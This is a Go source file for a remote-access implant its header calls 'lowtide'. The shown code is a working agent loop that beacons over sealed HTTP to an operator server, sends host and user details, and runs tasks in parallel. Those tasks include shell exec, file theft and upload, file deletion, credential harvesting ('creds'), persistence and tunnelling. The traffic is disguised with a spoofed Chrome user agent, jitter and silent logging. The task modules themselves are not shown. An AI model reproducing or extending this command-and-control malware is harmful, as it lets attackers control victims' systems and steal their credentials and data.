// Package agent implements the lowtide implant: a goroutine holds a sealed
// HTTP long-poll beacon open for tasks, dispatches them concurrently, and
// pushes each result as soon as it is ready through a dedicated endpoint.
// The agent only holds its own derived key, never the master key.
package agent

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"io"
	"log"
	mrand "math/rand/v2"
	"net/http"
	"os"
	"runtime"
	"strings"
	"sync"
	"time"

	"github.com/mrofcodyx/lowtide/internal/proto"
)

const defaultUA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"

type Config struct {
	Server         string
	Key            proto.Key // per-agent derived key (see proto.Key.AgentKey)
	ID             string
	Wait           time.Duration
	Jitter         float64
	Quiet          bool
	Insecure       bool
	TLSFingerprint string
	NoProxy        bool
	UserAgent      string
}

type Agent struct {
	cfg       Config
	id        string
	client    *http.Client
	logger    *log.Logger
	ua        string
	rmu       sync.Mutex
	pending   []proto.Result
	resNotify chan struct{}
	waitMu    sync.RWMutex
	wait      time.Duration
}

// RandomID returns hostname-rand4.
func RandomID() string {
	host, _ := os.Hostname()
	if host == "" {
		host = "host"
	}
	b := make([]byte, 2)
	rand.Read(b)
	return host + "-" + hex.EncodeToString(b)
}

func New(cfg Config) (*Agent, error) {
	cfg.Server = strings.TrimRight(cfg.Server, "/")
	if cfg.Server == "" {
		return nil, fmt.Errorf("empty server URL")
	}
	if cfg.Wait <= 0 {
		cfg.Wait = 20 * time.Second
	}
	if cfg.Wait > 60*time.Second {
		cfg.Wait = 60 * time.Second
	}
	if cfg.Jitter < 0 {
		cfg.Jitter = 0
	}
	if cfg.Jitter > 1 {
		cfg.Jitter = 1
	}
	id := cfg.ID
	if id == "" {
		id = RandomID()
	}
	logger := log.New(os.Stderr, "agent: ", log.LstdFlags)
	if cfg.Quiet {
		logger = log.New(io.Discard, "", 0)
	}
	tlsCfg, err := proto.ClientTLS(cfg.Insecure, cfg.TLSFingerprint)
	if err != nil {
		return nil, err
	}
	tr := &http.Transport{
		MaxIdleConns:        8,
		IdleConnTimeout:     90 * time.Second,
		TLSHandshakeTimeout: 10 * time.Second,
		TLSClientConfig:     tlsCfg,
	}
	if !cfg.NoProxy {
		tr.Proxy = http.ProxyFromEnvironment
	}
	ua := cfg.UserAgent
	if ua == "" {
		ua = defaultUA
	}
	return &Agent{
		cfg:       cfg,
		id:        id,
		client:    &http.Client{Transport: tr},
		logger:    logger,
		ua:        ua,
		resNotify: make(chan struct{}, 1),
		wait:      cfg.Wait,
	}, nil
}

func (a *Agent) ID() string { return a.id }

func (a *Agent) logf(format string, args ...any) {
	a.logger.Printf(format, args...)
}

func (a *Agent) waitDur() time.Duration {
	a.waitMu.RLock()
	defer a.waitMu.RUnlock()
	return a.wait
}

func (a *Agent) setWait(d time.Duration) {
	a.waitMu.Lock()
	if d >= time.Second && d <= 60*time.Second {
		a.wait = d
	}
	a.waitMu.Unlock()
}

// queueResult stores a finished result and wakes the result pump.
func (a *Agent) queueResult(r proto.Result) {
	a.rmu.Lock()
	a.pending = append(a.pending, r)
	a.rmu.Unlock()
	select {
	case a.resNotify <- struct{}{}:
	default:
	}
}

func (a *Agent) snapshotPending(n int) []proto.Result {
	a.rmu.Lock()
	defer a.rmu.Unlock()
	if len(a.pending) == 0 {
		return nil
	}
	if len(a.pending) < n {
		n = len(a.pending)
	}
	return append([]proto.Result(nil), a.pending[:n]...)
}

func (a *Agent) ackPending(ids []string) {
	if len(ids) == 0 {
		return
	}
	set := make(map[string]struct{}, len(ids))
	for _, id := range ids {
		set[id] = struct{}{}
	}
	a.rmu.Lock()
	kept := a.pending[:0]
	for _, r := range a.pending {
		if _, ok := set[r.TaskID]; !ok {
			kept = append(kept, r)
		}
	}
	a.pending = kept
	a.rmu.Unlock()
}

func (a *Agent) pendingCount() int {
	a.rmu.Lock()
	defer a.rmu.Unlock()
	return len(a.pending)
}

// Run is the agent main loop. It returns nil after a kill task.
func (a *Agent) Run() error {
	a.logf("id=%s server=%s", a.id, a.cfg.Server)
	go a.resultLoop()
	for {
		req := proto.BeaconReq{Beacon: a.beaconInfo(), Wait: a.waitDur().String()}
		var resp proto.BeaconResp
		if err := a.beaconCall(req, &resp); err != nil {
			a.logf("beacon: %v", err)
			time.Sleep(2 * time.Second)
			continue
		}
		for _, t := range resp.Tasks {
			if t.Type == "kill" {
				a.queueResult(proto.Result{TaskID: t.ID, OK: true, Stdout: "agent exiting\n"})
				a.flushWait(5 * time.Second)
				a.logf("killed")
				return nil
			}
			go a.runTask(t)
		}
		a.pause(len(resp.Tasks) > 0)
	}
}

func (a *Agent) pause(busy bool) {
	base := 60 * time.Millisecond
	if busy {
		base = 20 * time.Millisecond
	}
	extra := time.Duration(mrand.Float64() * a.cfg.Jitter * float64(400*time.Millisecond))
	time.Sleep(base + extra)
}

func (a *Agent) runTask(t proto.Task) {
	a.logf("task %s type=%s", t.ID, t.Type)
	res := a.handle(t)
	if res == nil {
		return
	}
	res.TaskID = t.ID
	a.queueResult(*res)
	a.logf("done %s ok=%v", t.ID, res.OK)
}

// resultLoop pushes queued results as soon as they appear, retrying until
// the server acknowledges them.
func (a *Agent) resultLoop() {
	for {
		select {
		case <-a.resNotify:
		case <-time.After(2 * time.Second):
		}
		a.flushResults(45 * time.Second)
	}
}

// flushResults sends pending results in batches of 16 and removes the ones
// the server acknowledged. It returns true when nothing is left queued.
func (a *Agent) flushResults(timeout time.Duration) bool {
	for {
		batch := a.snapshotPending(16)
		if len(batch) == 0 {
			return true
		}
		ctx, cancel := context.WithTimeout(context.Background(), timeout)
		var resp proto.ResultPushResp
		err := a.request(ctx, "/v1/agent/result", proto.ResultPush{Results: batch}, &resp)
		cancel()
		if err != nil {
			a.logf("result push: %v", err)
			time.Sleep(1500 * time.Millisecond)
			return false
		}
		before := a.pendingCount()
		a.ackPending(resp.Ack)
		if len(batch) < 16 {
			return true
		}
		if a.pendingCount() >= before {
			return false
		}
	}
}

// flushWait retries for up to d so a kill task can flush its final result.
func (a *Agent) flushWait(d time.Duration) {
	deadline := time.Now().Add(d)
	for {
		left := time.Until(deadline)
		if left <= 0 {
			return
		}
		if a.flushResults(left) && a.pendingCount() == 0 {
			return
		}
		time.Sleep(200 * time.Millisecond)
	}
}

func (a *Agent) handle(t proto.Task) *proto.Result {
	switch t.Type {
	case "exec":
		return a.modExec(t.Args)
	case "sysinfo":
		return a.modSysinfo()
	case "ps":
		return a.modPS()
	case "ls":
		return a.modLs(t.Args)
	case "cat":
		return a.modCat(t.Args)
	case "getmeta":
		return a.modGetMeta(t.Args)
	case "get":
		return a.modGet(t.Args)
	case "putchunk":
		return a.modPutChunk(t.Args)
	case "rm":
		return a.modRm(t.Args)
	case "recon":
		return a.modRecon()
	case "creds":
		return a.modCreds()
	case "persist":
		return a.modPersist(t.Args)
	case "tunnel_open":
		a.startTunnel(t.Args)
		return nil
	case "sleep":
		d, err := time.ParseDuration(proto.ArgString(t.Args, "duration"))
		if err != nil {
			return &proto.Result{OK: false, Error: "sleep: " + err.Error()}
		}
		a.setWait(d)
		return &proto.Result{OK: true, Stdout: fmt.Sprintf("beacon wait set to %s\n", d)}
	case "kill":
		return &proto.Result{OK: true, Stdout: "agent exiting\n"}
	default:
		return &proto.Result{OK: false, Error: "unknown task type " + t.Type}
	}
}

func (a *Agent) beaconInfo() proto.Beacon {
	host, _ := os.Hostname()
	user := os.Getenv("USER")
	if user == "" {
		user = "?"
	}
	return proto.Beacon{
		AgentID:  a.id,
		Hostname: host,
		User:     user,
		UID:      os.Getuid(),
		OS:       runtime.GOOS,
		Arch:     runtime.GOARCH,
		Kernel:   kernelRelease(),
		PID:      os.Getpid(),
		PPID:     os.Getppid(),
		Sleep:    a.waitDur().String(),
	}
}

// request seals req under the agent key + "a2s" for this agent id, POSTs it,
// and opens the "s2a" reply into resp.
func (a *Agent) request(ctx context.Context, path string, req any, resp any) error {
	body, err := proto.Seal(a.cfg.Key, "a2s", a.id, req)
	if err != nil {
		return err
	}
	r, err := http.NewRequestWithContext(ctx, http.MethodPost, a.cfg.Server+path, bytes.NewReader(body))
	if err != nil {
		return err
	}
	r.Header.Set("Content-Type", "application/json")
	r.Header.Set("User-Agent", a.ua)
	res, err := a.client.Do(r)
	if err != nil {
		return err
	}
	defer res.Body.Close()
	data, err := io.ReadAll(io.LimitReader(res.Body, 128<<20))
	if err != nil {
		return err
	}
	if res.StatusCode != http.StatusOK {
		return fmt.Errorf("http %d %s", res.StatusCode, strings.TrimSpace(string(data)))
	}
	if resp == nil {
		return nil
	}
	return proto.Open(a.cfg.Key, "s2a", a.id, data, resp)
}

func (a *Agent) beaconCall(req proto.BeaconReq, resp *proto.BeaconResp) error {
	ctx, cancel := context.WithTimeout(context.Background(), a.waitDur()+15*time.Second)
	defer cancel()
	return a.request(ctx, "/v1/agent/beacon", req, resp)
}
